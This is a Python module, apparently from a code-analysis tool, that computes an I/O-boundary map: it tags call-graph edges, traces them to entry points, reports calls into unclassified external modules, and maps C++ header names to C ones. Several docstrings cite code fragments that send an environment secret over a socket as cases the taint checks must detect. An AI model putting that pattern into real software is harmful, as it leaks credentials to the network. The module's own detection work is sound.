    # 'implements' + meta['protocol']='grpc' (audit-findings 0016) — matched
    # by the is_grpc_rpc_implementation predicate via _is_traceable_edge
    # below, NOT a set member (that would include every structural
    # 'implements').
})


def _is_traceable_edge(edge: Any) -> bool:
    """True if *edge* (an ``Edge``) is traceable for I/O-boundary reachability.

    Membership in :data:`_TRACEABLE_EDGE_TYPES`, OR the folded gRPC
    RPC-implementation edge (``implements`` + ``meta['protocol']='grpc'``,
    audit-findings 0016) — the one place io_boundary recognizes the folded
    form, preserving gRPC reachability without over-including structural
    ``implements`` edges.
    """
    return edge.edge_type in _TRACEABLE_EDGE_TYPES or is_grpc_rpc_implementation(
        edge.edge_type, edge.meta
    )


def _build_reverse_graph(edges: list[Edge]) -> dict[str, set[str]]:
    """Build reverse adjacency list (callee → callers) over traceable edge types.

    Includes FFI bridge edges so upstream walks cross language boundaries
    (e.g., Java native method → C JNI function → fopen).
    """
    reverse_graph: dict[str, set[str]] = {}
    for edge in edges:
        if _is_traceable_edge(edge):
            reverse_graph.setdefault(edge.dst, set()).add(edge.src)
    return reverse_graph


def _reachable_entry_points(
    seed: str,
    reverse_graph: dict[str, set[str]],
    entrypoint_ids: set[str],
) -> set[str]:
    """BFS backward from ``seed`` and return all entrypoints reachable."""
    reachable_eps: set[str] = set()
    visited: set[str] = set()
    queue = [seed]
    while queue:
        current = queue.pop(0)
        if current not in visited:
            visited.add(current)
            if current in entrypoint_ids:
                reachable_eps.add(current)
            for caller in reverse_graph.get(current, ()):
                if caller not in visited:
                    queue.append(caller)
    return reachable_eps


def _qualify(module_hint: Optional[str], name: str) -> str:
    """``module.name``, without doubling a qualifier ``name`` already carries.

    F3 Filter 3: when the dst's ``name`` already spells the module-qualified
    form (``re.MULTILINE`` under module ``re``), the naive prepend would give
    ``re.re.MULTILINE``. No module, no prefix.
    """
    if not module_hint or name.startswith(f"{module_hint}."):
        return name
    return f"{module_hint}.{name}"


def _compute_external_potential(
    edges: list[Edge],
    catalogs: dict[str, IoBoundaryCatalog],
    nodes_by_id: dict[str, dict[str, Any]],
    ep_map: dict[str, set[str]],
    first_party_packages: AbstractSet[str] = frozenset(),
) -> list[IoChain]:
    """Synthesize ``external_potential`` IoChains for unmatched boundary edges.

    For every edge whose ``meta.io_boundary`` is unset
    (so the catalog did not classify it) and whose dst is a synthetic
    external-boundary node (``meta.external_boundary == True``), emit a
    chain into the ``external_potential`` bucket so the user sees
    "first-party code reaches into untrusted territory" as a first-class
    signal.

    Filters:
    - Only edge types in :data:`_TRACEABLE_EDGE_TYPES` (same set the
      reverse-graph uses).
    - The dst's module slot must NAME a module: a receiver-unresolved
      placeholder (``external``) is skipped (F3 Filter 1, INV-toguh).
    - The dst MUST be in ``nodes_by_id`` AND be marked
      ``meta.external_boundary``.
    - The CALLEE's catalogue (:func:`catalog_for_call`, the one the tagger
      asked) MUST be loaded (``catalog.is_supported``); we don't speculate
      about languages we can't classify at all.
    - The composed primitive name (``module.name`` from the dst ID, in that
      catalogue's terms) MUST NOT be in the catalog's ``stdlib_other`` set —
      those are stdlib symbols we know are not IO, so they aren't catalog
      gaps.
    - The edge MUST NOT be a call its analyzer left tied among the overloads
      of ONE callable of the repository (``candidates.every_site_tied``: a
      ``candidates`` list of one qualified name, at EVERY call site the stub
      stands for). Such a stub says each call runs one of those
      declarations, so it is no call into a module that was not analysed. A
      list of declarations of different owners says only that the owner was
      not known, and a stub one of whose sites states no tie may still
      leave: both are still reported.

    Annotation:
    - When the answering catalogue is ``status: in_progress``,
      ``dst_classification_unreliable=True`` is set on each chain.
      (Suppressing the chain entirely would silently hide data; the
      annotation lets users see them while knowing the absence-of-
      catalog-hit isn't authoritative.)
    - ``first_party`` when :func:`is_first_party_module` (verify-claims'
      predicate, given ``first_party_packages`` from the repository's
      manifests) calls the single module the slot names the repository's
      own: listed apart in :func:`untraced_modules`, never dropped.
    """
    from .taint import _module_from_symbol_path

    analyzed = analyzed_modules(edge.src for edge in edges)
    chains: list[IoChain] = []
    for edge in edges:
        meta = edge.meta
        if meta and meta.get("io_boundary"):
            continue
        if not _is_traceable_edge(edge):
            continue
        dst_node = nodes_by_id.get(edge.dst)
        if dst_node is None:
            continue
        dst_meta = dst_node.get("meta") or {}
        if not dst_meta.get("external_boundary"):
            continue
        if meta and every_site_tied(
            meta, lambda i: (nodes_by_id.get(i) or {}).get("qualified_name"),
        ):
            continue

        # THE CALLEE'S CATALOGUE, the one the tagger just asked
        # (:func:`catalog_for_call`), not the caller's (WI-tobit): a python
        # caller's call into a C library is judged by the C catalogue, and a
        # cgo ``go:C:`` call too. ``target_hint`` is the module in that
        # catalogue's terms (None for a cgo call); the hint the EDGE states
        # stays the chain's module below.
        edge_dst_ref = getattr(edge, "dst_ref", None)
        catalog, target_hint = catalog_for_call(catalogs, edge.dst, edge_dst_ref)
        if catalog is None or not catalog.is_supported:
            continue

        # Compose primitive name from module hint + dst name. Module hint
        # is the most useful disambiguator (huggingface_hub.snapshot_download
        # vs anything.snapshot_download); name alone would collapse them.
        # Prefer the structured ExternalRef when present — it's the
        # canonical source of truth for external-target edges and bypasses
        # the colon-split fallback heuristic (WI-tihup). Use getattr so
        # MockEdge-style test doubles without the dst_ref attribute fall
        # through cleanly.
        if edge_dst_ref is not None:
            module_hint = edge_dst_ref.module_path
            dst_name = dst_node.get("name") or edge_dst_ref.name
        else:
            module_hint = _extract_module_hint(edge.dst) or ""
            dst_name = dst_node.get("name") or _extract_callee_name(edge.dst)

        # F3 Filter 1: skip a RECEIVER-UNRESOLVED target -- the placeholder
        # whose module slot names nothing (``python:external:0-0:frob``). Such
        # a call reports "we don't know what this is", not "first-party code
        # reaches a named library the catalogue cannot classify", and it is the
        # largest population.
        #
        # KEYED ON THE MODULE SLOT, NOT ON ``is_resolved`` (INV-toguh).
        # ``is_resolved`` means in-repo-ness (ADR-0037 ruling 1), so EVERY edge
        # into an external placeholder is ``is_resolved=False`` by definition;
        # skipping on it would drop every edge the external-boundary test above
        # admits and leave the bucket empty.
        if not module_hint or module_hint == "external":
            continue
        # F3 Filter 3 (no doubled qualifier) lives in ``_qualify``. A
        # ``module-set-`` handle is shown as the headers it names.
        primitive = _qualify(expand_module_slot(module_hint), dst_name)

        # Filter out stdlib non-IO symbols — those aren't catalog gaps. Asked
        # in the answering catalogue's terms (a cgo ``C.fopen`` is C's
        # ``fopen``).
        if _qualify(target_hint, dst_name) in catalog.stdlib_other:
            continue

        # F3 Filter 2: closed-world skip, per-module gated. When the catalog
        # has enumerated EVERY module the slot could name
        # (:func:`unenumerated_disjuncts`, the ALL rule verify-claims uses:
        # every I/O primitive each exposes was audited), an unmatched call is
        # provably NOT I/O, so the external_potential chain is suppressed.
        # Otherwise the chain is emitted and the user still sees the gap.
        # Asked of ``target_hint``, the module in the answering catalogue's
        # terms; a cgo call (no C module) is never suppressed by it.
        slot = (
            unenumerated_disjuncts(
                catalog, target_hint,
                type_owner=(edge.meta or {}).get("slot_type_owner"),
            ) if target_hint
            else SlotEnumeration([], [])
        )
        if slot.all_enumerated:
            continue
        # One untraced module per unenumerated disjunct of a multi-module
        # slot, under the catalogue's key -- the module verify-claims names
        # -- and the slot itself otherwise.
        untraced_as = (
            tuple(spellings[-1] for spellings in slot.unenumerated)
            if len(slot.disjuncts) > 1 else (module_hint,)
        )
        # The repository's own module, in verify-claims' spelling and by its
        # predicate (WI-tobit). A multi-module slot is never asked, as there.
        gate_module = _module_from_symbol_path(edge.dst, edge_dst_ref)
        first_party = len(slot.disjuncts) <= 1 and bool(gate_module) and (
            is_first_party_module(
                edge.dst.split(":", 1)[0], gate_module,
                importer=symbol_path_slot(edge.src),
                analyzed=analyzed, packages=first_party_packages,
            )
        )

        sc = dst_node.get("supply_chain") or {}
        chain = IoChain(
            boundary="external_potential",
            primitive=primitive,
            io_edge_src=edge.src,
            io_edge_dst=edge.dst,
            entry_points=sorted(ep_map.get(edge.src, set())),
            dst_tier=sc.get("tier"),
            dst_tier_name=sc.get("tier_name"),
            dst_external_boundary=True,
            dst_classification_unreliable=(catalog.status == "in_progress"),
            dst_ecosystem=dst_meta.get("ecosystem"),
            io_module=module_hint,
            untraced_as=untraced_as,
            first_party=first_party,
        )
        chains.append(chain)
    return chains


def compute_boundary_map(
    edges: list[Edge],
    catalogs: dict[str, IoBoundaryCatalog],
    *,
    entrypoint_ids: set[str] | None = None,
    nodes_by_id: dict[str, dict[str, Any]] | None = None,
    first_party_packages: AbstractSet[str] = frozenset(),
) -> BoundaryMap:
    """Compute the I/O boundary map from a set of edges.

    Tags edges with I/O boundary metadata (in-place), then aggregates
    tagged edges by boundary type. When ``entrypoint_ids`` is provided,
    traces backward from each IO edge through the call graph to find
    which entrypoints can reach each IO call.

    Args:
        edges: List of Edge objects (mutated: io_boundary metadata stamped).
        catalogs: Language → IoBoundaryCatalog mapping.
        entrypoint_ids: Optional set of entrypoint symbol IDs. When
            provided, populates ``entry_points`` on each IoChain and
            BoundaryMapEntry.
        nodes_by_id: Optional ``{symbol_id: node_dict}`` lookup. When
            provided, each IoChain picks up the dst symbol's
            ``supply_chain.tier`` / ``tier_name`` and ``meta.external_boundary``
            so downstream consumers (verify-claims, sketch) can distinguish
            "first-party calls first-party I/O" from "first-party calls
            tier-3 wrapper that may reach the network." Older JSON
            files may lack boundary nodes; in that case the dst lookup yields
            ``None`` and chain.dst_tier stays ``None``.
        first_party_packages: The names the repository publishes itself
            under (``supply_chain.collect_first_party_package_names``), so an
            ``external_potential`` call into one of them is listed under
            ``untraced_modules["first_party"]`` (:func:`is_first_party_module`).

    Returns:
        BoundaryMap with per-boundary-type aggregation.
    """
    # Phase 1b side effect: tag boundary-bearing edges in place.
    # ``total_io_edges`` on the returned ``BoundaryMap`` is the
    # post-external_potential chain count (computed below), NOT the
    # pre-external_potential ``tagged_count`` this call returns (INV-pubom).
    tag_io_boundaries(edges, catalogs)

    # Reverse call graph — shared by EP tracing and leaf-caller expansion
    reverse_graph = _build_reverse_graph(edges)
    # A construction reaches the initializer (WI-satal). py / js_ts / dart land
    # ``instantiates`` on the CLASS, so an I/O call inside ``__init__`` would
    # trace back to no caller at all and list no entry point. Needs the nodes to
    # tell a class and its initializer apart; without them nothing is added.
    if nodes_by_id:
        for caller, initializer, _line in construction_calls(nodes_by_id.values(), edges):
            reverse_graph.setdefault(initializer, set()).add(caller)

    # Reverse-trace from IO edges to entrypoints (Phase 1c)
    ep_map: dict[str, set[str]] = {}
    if entrypoint_ids:
        io_sources: set[str] = set()
        for edge in edges:
            if edge.meta and edge.meta.get("io_boundary"):
                io_sources.add(edge.src)
        for io_src in io_sources:
            ep_map[io_src] = _reachable_entry_points(
                io_src, reverse_graph, entrypoint_ids
            )

    # Aggregate tagged edges by boundary type
    by_boundary: dict[str, list[IoChain]] = {}
    for edge in edges:
        meta = edge.meta
        if meta is None:
            continue
        boundary = meta.get("io_boundary")
        if boundary is None:
            continue
        primitive = meta.get("io_primitive", "")
        chain_eps = sorted(ep_map.get(edge.src, set()))
        # Tier lookup on the dst Symbol — only available when the caller
        # passed nodes_by_id and the dst is in the lookup. Boundary nodes
        # are in behavior_map["nodes"], so this resolves for external dsts
        # too.
        dst_tier: Optional[int] = None
        dst_tier_name: Optional[str] = None
        dst_external = False
        dst_ecosystem: Optional[str] = None
        if nodes_by_id is not None:
            dst_node = nodes_by_id.get(edge.dst)
            if dst_node is not None:
                sc = dst_node.get("supply_chain") or {}
                dst_tier = sc.get("tier")
                dst_tier_name = sc.get("tier_name")
                dst_meta = dst_node.get("meta") or {}
                dst_external = bool(dst_meta.get("external_boundary"))
                dst_ecosystem = dst_meta.get("ecosystem")
        # ONE CHAIN PER SIMULTANEOUSLY-TRUE BOUNDARY (INV-zumin). Chains are
        # what a ``must_not_exist`` claim counts, so chains built from the
        # single ``io_boundary`` string would leave a scala
        # ``Process.apply`` launch undetectable as a subprocess however the
        # rows were written. ``io_boundaries`` is absent for every primitive
        # that is not simultaneously true, so this falls back to exactly one
        # chain and the single-boundary majority pays nothing.
        for chain_boundary in boundaries_of(meta):
            by_boundary.setdefault(chain_boundary, []).append(IoChain(
                boundary=chain_boundary,
                primitive=primitive,
                io_edge_src=edge.src,
                io_edge_dst=edge.dst,
                entry_points=chain_eps,
                dst_tier=dst_tier,
                dst_tier_name=dst_tier_name,
                dst_external_boundary=dst_external,
                dst_ecosystem=dst_ecosystem,
                unvouched=meta.get("io_unvouched") is True,
            ))

    # external_potential second pass.  Synthesize chains
    # for unmatched edges whose dst is a synthetic external-boundary
    # node — i.e., first-party code reaches into untrusted territory
    # the catalog doesn't classify.  Surfaces the structural answer to
    # "the catalog can't enumerate every popular wrapper": instead of
    # adding entries for huggingface_hub / requests / okhttp / etc., the
    # bucket emits one chain per such call so the user can see the
    # surface area as a first-class signal.
    if nodes_by_id is not None:
        ext_chains = _compute_external_potential(
            edges, catalogs, nodes_by_id, ep_map, first_party_packages,
        )
        if ext_chains:
            by_boundary["external_potential"] = ext_chains

    # Build boundary map entries, including leaf-caller roll-ups (WI-darad).
    # INV-pubom canonical definition (WI-huhit/WI-foduh): ``total_io_edges``
    # is the REAL/verified I/O surface — the chain count across confirmed
    # boundary categories, EXCLUDING the disclosed-only buckets
    # (``_DISCLOSED_ONLY_BOUNDARIES``: ``external_potential``, unclassified
    # calls into named external modules, and the launch / deferred-crossing
    # buckets). The ``*_edges`` fields disclose those separately so they do
    # not inflate the headline.
    # Both the unfiltered (``BoundaryMap.to_dict``) and the filtered
    # (``cmd_io_boundaries``) JSON paths — and the text headline — agree on this
    # real-categories count; see the writer-contract validator for the runtime
    # check.
    leaf_ep_cache: dict[str, set[str]] = {}
    entries: dict[str, BoundaryMapEntry] = {}
    for boundary, chains in by_boundary.items():
        leaf_callers, entry_points_per_leaf = compute_leaf_rollups(
            chains, reverse_graph, entrypoint_ids, leaf_ep_cache,
        )
        entries[boundary] = BoundaryMapEntry(
            boundary=boundary,
            chains=chains,
            entry_points=sorted({ep for c in chains for ep in c.entry_points}),
            primitives_used=sorted({c.primitive for c in chains}),
            leaf_callers=leaf_callers,
            entry_points_per_leaf=entry_points_per_leaf,
        )
    bmap = BoundaryMap(
        entries=entries,
        total_io_edges=sum(
            len(e.chains) for k, e in entries.items()
            if k not in _DISCLOSED_ONLY_BOUNDARIES
        ),
        external_potential_edges=disclosed_chain_count(entries, "external_potential"),
        command_launch_edges=disclosed_chain_count(entries, "command_launch"),
        net_listen_edges=disclosed_chain_count(entries, "net_listen"),
        db_compose_edges=disclosed_chain_count(entries, "db_compose"),
        ipc_listen_edges=disclosed_chain_count(entries, "ipc_listen"),
        untraced_modules=untraced_modules(by_boundary.get("external_potential", ())),
    )

    return bmap


def disclosed_chain_count(
    entries: Mapping[str, BoundaryMapEntry], boundary: str,
) -> int:
    """Chain count of one DISCLOSED-ONLY bucket, zero when the bucket is absent.

    One helper for the five ``*_edges`` disclosure fields rather than five
    copies of the same conditional: a hand-written ``if "net_listen" in
    entries`` pasted under a new name counts the wrong bucket, and ``cmd_io_boundaries``
    rebuilds the envelope with the same five fields on its filtered path.
    """
    return len(entries[boundary].chains) if boundary in entries else 0


def compute_leaf_rollups(
    chains: list[IoChain],
    reverse_graph: dict[str, set[str]],
    entrypoint_ids: Optional[set[str]] = None,
    leaf_ep_cache: Optional[dict[str, set[str]]] = None,
) -> tuple[list[str], dict[str, list[str]]]:
    """Compute the leaf-caller roll-ups for a chain set (WI-darad).

    A "leaf caller" of an io_edge_src is an immediate caller of that src
    in the reverse graph; when src has no callers, src itself is its own
    leaf (the primitive is invoked directly from that function).

    Exposed at module level so the CLI's filter pass (cmd_io_boundaries)
    can recompute rollups for a subset of chains after dropping test-file
    chains or applying --primitive — otherwise the BoundaryMapEntry it
    rebuilds loses the rollups and reports chain_count>0 with
    leaf_callers=[] (WI-rubir).

    ``leaf_ep_cache`` lets callers reuse entry-point reachability sets
    across multiple boundary types in the same map; pass ``None`` to use
    a per-call scratch cache.
    """
    if leaf_ep_cache is None:
        leaf_ep_cache = {}
    leaf_set: set[str] = set()
    per_leaf: dict[str, set[str]] = {}
    for chain in chains:
        callers = reverse_graph.get(chain.io_edge_src, set())
        leaves = callers if callers else {chain.io_edge_src}
        for leaf in leaves:
            leaf_set.add(leaf)
            if entrypoint_ids:
                if leaf not in leaf_ep_cache:
                    leaf_ep_cache[leaf] = _reachable_entry_points(
                        leaf, reverse_graph, entrypoint_ids
                    )
                per_leaf.setdefault(leaf, set()).update(leaf_ep_cache[leaf])
    return (
        sorted(leaf_set),
        {leaf: sorted(eps) for leaf, eps in per_leaf.items()},
    )


# ---------------------------------------------------------------------------
# Boundary-tagging pass (ADR-0016 Phase 1b)
# ---------------------------------------------------------------------------


# C and C++ spell a header three ways for one module: the catalogue declares
# the STEM (``stdio``), the source writes the FILENAME (``stdio.h``), and C++
# adds a third (``<cstdio>``). The filename suffix is stripped by rule. The
# C++ spelling is NOT -- stripping a leading ``c`` from an arbitrary module
# slot would maul ``crypto``, ``cmark`` and every other module that
# legitimately starts with one -- so it is carried by the CLOSED table below.
_HEADER_SUFFIXES = HEADER_SUFFIXES

#: The C++ standard library's own name for each C library header, mapped to
#: the C header STEM ``c.yaml`` keys its rows under (WI-hilot). A CLOSED list,
#: which is what the leading-``c`` objection says an open rule cannot be:
#: ISO C++ [headers] "C++ headers for C library facilities" (cassert ...
#: cwctype), the five C++17-deprecated / C++20-removed ones toolchains still
#: ship (ccomplex, ciso646, cstdalign, cstdbool, ctgmath), and C++26's two
#: C23 additions (cstdbit, cstdckdint, P3370). [support.c.headers] makes
#: ``<cX>`` declare what ``<X.h>`` declares, in namespace ``std`` (and in
#: practice the global one too), so ``getenv`` after ``#include <cstdlib>`` IS
#: ``stdlib.getenv``.
#:
#: Without it, a C++ file spelling its C headers the C++ way loses the C half
#: of its catalogue: the slot ``cstdlib,cstring,sys/socket.h`` names no C row,
#: and because a non-sentinel slot suppresses the short-name fallback,
#: ``getenv`` / ``fopen`` / ``printf`` there would classify as NOTHING.
_CXX_C_LIBRARY_HEADERS: Final[Mapping[str, str]] = {
    "cassert": "assert", "cctype": "ctype", "cerrno": "errno",
    "cfenv": "fenv", "cfloat": "float", "cinttypes": "inttypes",
    "climits": "limits", "clocale": "locale", "cmath": "math",
    "csetjmp": "setjmp", "csignal": "signal", "cstdarg": "stdarg",
    "cstddef": "stddef", "cstdint": "stdint", "cstdio": "stdio",
    "cstdlib": "stdlib", "cstring": "string", "ctime": "time",
    "cuchar": "uchar", "cwchar": "wchar", "cwctype": "wctype",
    "ccomplex": "complex", "ciso646": "iso646", "cstdalign": "stdalign",
    "cstdbool": "stdbool", "ctgmath": "tgmath",
    "cstdbit": "stdbit", "cstdckdint": "stdckdint",
}

#: The languages whose module slot carries ``#include`` names, the only ones
#: :data:`_CXX_C_LIBRARY_HEADERS` applies to. SCOPED BY LANGUAGE, NOT BY
#: SPELLING, because one key is a real module elsewhere: Python's ``cmath``
#: (complex math) is not its ``math``, and ``math`` is a declared
#: ``module_completeness`` entry there, so an unscoped table would let the
#: coverage gate vouch for ``cmath`` on the strength of an audit of ``math``.
#: ``c`` is included because a header the C analyzer parses can be C++
#: (a ``.h`` holding C++); a C translation unit cannot include ``<cstdio>``.
_INCLUDE_SLOT_LANGUAGES: Final = frozenset({"c", "cpp"})


def prefer_exact_owner(
    rows: Sequence[Any], module_hint: str, language: str | None = None,
) -> list[Any]:
    """The rows whose module IS what the slot names, else every row (INV-vusum).

    The module filter admits a row whenever ``_module_matches`` relates its
    module to the slot, and that relation is deliberately loose: a TYPE sits
    under its package by the component rule, so a slot naming
    ``requests.Session`` admits both ``requests.Session.get`` and the package
    function ``requests.get``. Selection takes the FIRST-DECLARED row, which
    in such a pair is the function, so without this a receiver call is
    credited to the package function. Such function/method pairs ship in go,
    javascript, python and rust.

    A NARROWING, NOT A FILTER. When some row's module equals a spelling of the
    slot exactly, only those rows remain; when none does, every row the module
    filter kept is returned, so no match the filter admits is lost (java's
    unqualified ``System`` still reaches ``java.lang.System``). The shipped
    pairs carry one boundary on both rows, so this changes which primitive
    is REPORTED and never a boundary, zone or verdict.

    One helper for both consumers, ``lookup_with_module`` and taint's
    ``_lookup_named_entry``, so they cannot disagree about which row a call
    reaches (INV-motos's shape). Duck-typed: each row exposes ``.module``.
    """
    wanted = {
        normalize_module_separators(c).casefold()
        for c in _module_hint_candidates(module_hint, language)
    }
    exact = [
        r for r in rows
        if normalize_module_separators(r.module).casefold() in wanted
    ]
    return exact or list(rows)


#: The arms of :func:`named_lookup_arm`, in the order it tries them.
NAMED_ARM_QUALIFIED: Final = "qualified"
NAMED_ARM_MODULE: Final = "module"
NAMED_ARM_GATE: Final = "gate"


def named_lookup_arm(
    qualified_rows: Sequence[Any],
    short_rows: Sequence[Any],
    module_hint: str | None,
    *,
    call_construct: str | None = None,
    language: str | None = None,
) -> tuple[str, list[Any]]:
    """Which arm decides a named catalogue lookup, and the rows it may pick from.

    ONE RULE FOR BOTH CONSUMERS (INV-foda). ``lookup_with_module`` and taint's
    ``_lookup_named_entry`` answer the same question -- which catalogue row is
    this call -- so they share the arm ORDER, the disjunctive-slot split
    (INV-funuf), the method-on-a-disjunction arm (INV-nizom),
    separator-insensitive qualified names and the ``<external>`` placeholder
    through this one function. Divergence is a false all-clear: c/cpp put the
    file's ``#include`` list in the slot, so if taint compared the joined
    string while io split it, every ``send`` / ``recv`` / ``getenv`` in a file
    with two includes would be an io boundary with NO taint entry, and
    ``send(fd, getenv("API_KEY"), ...)`` would confirm "no secret reaches the
    network".

    The arms, in order:

    1. ``qualified`` -- an exact qualified-name hit names the primitive
       outright, whatever the slot says. Each caller computes these rows,
       because the two index the catalogue differently.
    2. ``module`` -- a usable slot filters the short-name rows to those it can
       name, spelling by spelling (:func:`_module_hint_candidates`). An empty
       result is a REFUSAL: a present, mismatched module is evidence this is a
       different symbol (``crypto/rand.Read`` is not ``net.Conn.Read``).
    3. ``gate`` -- no usable slot (none, or a placeholder in
       :data:`_UNRESOLVED_MODULE_PLACEHOLDERS_IO`, ADR-0017 §3a): the caller
       hands the rows to :func:`gate_named_entry` after its own narrowing.

    QUALIFIED FIRST, deliberately: filtering first can refuse a real primitive
    the qualified name identifies (``csv.writer`` called through
    ``defusedcsv`` is a real csv write that the qualified arm classifies and the filter refuses).
    A refusal is the silent direction: a missed row reads ``confirmed``, a
    spurious one reads ``violated``.

    ``language`` is the language of the CALL (the catalogue's, for io; the
    callee's, for taint). It decides only which spellings a slot may take
    (:func:`module_hint_disjuncts`: C++'s ``<cstdlib>`` is C's ``stdlib``
    in c/cpp and nowhere else, WI-hilot), so both consumers must pass it or
    they would disagree about a ``cstdlib`` slot.

    Returns ``(arm, rows)``; ``rows`` is empty only on a refusal or when there
    was nothing to choose from. Duck-typed: each row exposes ``.module`` and
    ``.kind``.
    """
    if qualified_rows:
        return NAMED_ARM_QUALIFIED, list(qualified_rows)
    if not short_rows:
        return NAMED_ARM_MODULE, []
    if module_hint and module_hint not in _UNRESOLVED_MODULE_PLACEHOLDERS_IO:
        candidates = _module_hint_candidates(module_hint, language)
        filtered = [
            p for p in short_rows
            if any(_module_matches(p.module, c) for c in candidates)
        ]
        # A DISJUNCTIVE slot is file context, not receiver evidence
        # (INV-nizom), so the F3 construct rule applies to it exactly as it
        # applies to no hint at all. ``cpp.py`` joins every ``#include`` in
        # the file into one slot and says so itself — "this call could be
        # from any of the included headers" — which is an uncertainty set;
        # without this, ``fut.wait()`` in a unit that includes
        # ``<sys/wait.h>`` would match ``sys/wait.wait`` (kind=function) on it.
        #
        # ARITY IS THE DISCRIMINATOR, and _module_hint_candidates already
        # computes it: a language emitting ONE module per slot expands to a
        # single candidate (``os``, ``fmt``, ``java.io.File``) and never
        # reaches this branch. That distinction is load-bearing rather than
        # cosmetic — ``call_construct == "method"`` does NOT mean "instance
        # method". Go spells ``os.Open(p)`` as a selector expression,
        # indistinguishable in shape from ``f.Close()``, and stamps both
        # ``method``; a rule keyed on the construct ALONE would remove true
        # matches (``os.Open``, ``os.Stat``, ``fmt.Fprintln``,
        # ``net/http.NewRequest``, ``logging.exception``) along with the
        # false positives it targets. A definite module
        # slot is precisely what disambiguates those, which is why the gate
        # defers to it and why this refusal must not.
        #
        # READ IN THE AXIS'S TERMS (ADR-0059), this drops rows CALLED ON A
        # NAMED OWNER when the stamp says ``method`` and the slot does not
        # say which owner the call is on. A ``method`` stamp alone is not
        # evidence of an instance receiver: Go stamps it on ``os.Open`` and
        # java on a qualified static. So the arm must not fire on a slot
        # that DOES name the owner. A single module does, and so does a
        # disjunction whose every entry spells the same owner in another
        # package (java's wildcard slot, :func:`slot_names_one_owner`).
        # Without that exemption, java's statics could not be keyed as the
        # functions they are (INV-zikab step 4).
        if (call_construct == "method" and len(candidates) > 1
                and not slot_names_one_owner(module_hint)):
            filtered = [p for p in filtered if not called_on_a_named_owner(p.kind)]
        return NAMED_ARM_MODULE, (
            prefer_exact_owner(filtered, module_hint, language)
            if filtered else []
        )
    return NAMED_ARM_GATE, list(short_rows)


#: Shipped catalogues by language for :func:`declared_by_an_included_header`,
#: consulted once per resolved cross-file call, so loaded once per process.
_INCLUDED_HEADER_CATALOGS: dict[str, IoBoundaryCatalog] = {}


def declared_by_an_included_header(
    language: str, callee_name: str, system_includes: Sequence[str],
) -> bool:
    """Whether a header this translation unit includes declares ``callee_name``.

    The C and C++ resolvers (WI-rimon) bind a free-function call by NAME to any
    same-named in-repo definition, so a vendored platform shim re-implementing
    ``sendto`` for another OS (an SGX, NuttX or Win32 shim)
    would capture every ``sendto`` in the repository -- and a resolved call is
    never classified (taint's resolved-edge gate refuses a first-party symbol
    matched by name alone, rightly), so the socket I/O would vanish and
    ``sendto(fd, getenv("K"), ...)`` would confirm "no secret reaches the
    network".

    C decides this, not a repository-shape heuristic. A translation unit that
    includes ``<sys/socket.h>`` calls the ``sendto`` that header DECLARES. A
    same-named definition in another file must match that prototype or the
    build fails, so it can only be a link-time interposer or a platform
    replacement of the same contract, and name resolution cannot see which one
    the build links. Either way the call is the catalogued primitive. (A
    definition in the CALLING file is visible to it by C scoping and is the
    caller's business -- the resolvers keep it.)

    "Declares" is asked of the catalogue by the ONE row-choice rule
    (:func:`named_lookup_arm`, through ``lookup_with_module``) with the include
    list as the disjunctive module slot, so this cannot disagree with how the
    unresolved edge the call becomes will be classified.
    """
    if not system_includes:
        return False
    kept_work.used(declared_by_an_included_header, language)
    catalog = _INCLUDED_HEADER_CATALOGS.get(language)
    if catalog is None:
        with kept_work.filling(declared_by_an_included_header, language):
            catalog = _INCLUDED_HEADER_CATALOGS[language] = load_catalog(language)
    return catalog.lookup_with_module(
        callee_name, ",".join(system_includes), call_construct="function",
    ) is not None


def _module_hint_candidates(
    module_hint: str, language: str | None = None,
) -> list[str]:
    """Expand a module slot into the spellings it may legitimately stand for.

    ``cpp.py`` sets an unresolved call's module slot to the
    COMMA-JOINED list of every ``#include <...>`` in the file, and documents the
    contract in its own comment: "the semantics is 'this call could be from any
    of the included headers'; downstream consumers may split the module_hint on
    commas if they need per-header resolution." This function does the split
    (INV-funuf).
    The whole joined string handed to :func:`_module_matches`, which is EXACT
    by design, would match nothing for a multi-include file — and a
    single-include file would miss too, because the slot keeps ``stdio.h``
    while ``c.yaml`` declares ``stdio``.

    What the split recovers is the security surface — ``getenv`` (a taint
    SOURCE), ``fork`` / ``execvp`` / ``waitpid``, and the whole
    ``socket`` / ``bind`` / ``connect`` / ``listen`` / ``send`` / ``recv`` set.

    THE EXPANSION IS ADDITIVE AND BOUNDED. The full slot is offered first, so a
    language emitting ONE module per slot is unaffected — for such a hint the
    parts collapse back to the whole and the result is byte-identical. And a
    disjunction is bounded by what the file actually includes: a translation
    unit that never includes ``<sys/socket.h>`` still cannot match a
    ``sys/socket`` entry, whatever it names its functions.

    THE FALSE-POSITIVE SHAPE: ``wait`` in a file that genuinely includes
    ``<sys/wait.h>`` where the call is ``std::condition_variable::wait`` or
    ``std::future::wait`` — C++ METHODS wearing a POSIX function's name. The
    discriminator that settles them is ``call_construct``: the cpp analyzer
    stamps member calls ``method``, and the INV-nizom arm of
    :func:`named_lookup_arm` refuses function rows to a method call on a
    disjunctive slot. Routing the whole disjunction through
    :func:`gate_named_entry` instead is rejected: ``ambiguous_names`` holds
    ``bind``/``connect``/``listen``/``recv``/``send``/``stat``/``wait``, so it
    would discard true positives wholesale. The direction also favours
    expansion: a false boundary makes a claim read ``violated`` (loud), while
    a missed one makes it read ``confirmed`` (silent), and the silent
    direction is the worse one.
    """
    out: list[str] = []
    seen: set[str] = set()

    def add(value: str) -> None:
        if value and value not in seen:
            seen.add(value)
            out.append(value)

    module_hint = expand_module_slot(module_hint)
    add(module_hint)
    for spellings in module_hint_disjuncts(module_hint, language):
        for spelling in spellings:
            add(spelling)
    return out


def module_hint_disjuncts(
    module_hint: str, language: str | None = None,
) -> list[list[str]]:
    """The slot's disjuncts, each with the spellings it may legitimately take.

    THE SAME EXPANSION AS :func:`_module_hint_candidates`, GROUPED. That function
    flattens every disjunct's spellings into one list because CLASSIFICATION asks
    an ANY question — does any spelling of any disjunct name a primitive. The
    COVERAGE gate asks the opposite-direction question and needs the grouping to
    ask it: a non-match is informative only if EVERY module the call could have
    come from was enumerated, so one unenumerated disjunct is enough to leave the
    call unexamined.

    That is why the flattened form cannot simply be reused (INV-zimud). Both
    callers derive from this one function so the two questions cannot drift about
    what a disjunct IS — the "one fact, two homes" failure.

    ``[["stdio.h", "stdio"]]`` for a single-module slot, so a language emitting
    one module per slot collapses to a single disjunct and the ALL question
    reduces to the single-module question.

    A disjunct's spellings are: itself; its STEM when it ends in a header
    suffix; and, when ``language`` is c or cpp, the C stem of a C++ C-library
